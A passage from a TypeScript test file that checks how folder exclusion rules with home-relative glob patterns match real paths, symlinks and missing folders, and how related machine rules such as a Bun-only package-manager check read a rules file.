			expect(mainCheckoutExcluded(join(fakeHome, "g"))).toBe(false);
			expect(mainCheckoutExcluded(hit)).toBe(true);
		});
		withRules(excluding("~/g/on*"), () => {
			expect(mainCheckoutExcluded(hit)).toBe(true);
			expect(mainCheckoutExcluded(dir("g", "two"))).toBe(false);
		});
	});

	test("glob characters other than `*` are literal", () => {
		const folder = dir("lit", "a.b");
		const other = dir("lit", "axb");
		withRules(excluding("~/lit/a.b"), () => {
			expect(mainCheckoutExcluded(folder)).toBe(true);
			expect(mainCheckoutExcluded(other)).toBe(false);
		});
		withRules(excluding("~/lit/a.*"), () => {
			expect(mainCheckoutExcluded(folder)).toBe(true);
			expect(mainCheckoutExcluded(other)).toBe(false);
		});
	});

	test("the real path of the folder is compared, whichever spelling either side uses", () => {
		const real = dir("rp", "real");
		const link = join(fakeHome, "rp", "link");
		symlinkSync(real, link);
		withRules(excluding("~/rp/real"), () => expect(mainCheckoutExcluded(link)).toBe(true));
		withRules(excluding("~/rp/link"), () => expect(mainCheckoutExcluded(real)).toBe(true));
	});

	test("a folder that does not exist is compared by its own path", () => {
		withRules(excluding("~/gone/*"), () => {
			expect(mainCheckoutExcluded(join(fakeHome, "gone", "x"))).toBe(true);
			expect(mainCheckoutExcluded(join(fakeHome, "elsewhere", "x"))).toBe(false);
		});
	});

	test("the other rules read a file with or without the key the same way", () => {
		for (const rules of ['{"bunOnly": true, "noChrome": true}', excluding("~/x"), '{"bunOnly": true, "noChrome": true, "mainCheckouts": 7}']) {
			withRules(rules, () => expect(machineRuleProblem("npm install x")).toBeString());
		}
		withRules('{"bunOnly": true, "mainCheckouts": {"exclude": ["~/x"]}}', () => expect(machineRuleProblem("npm install x")).toBeUndefined());
	});
});
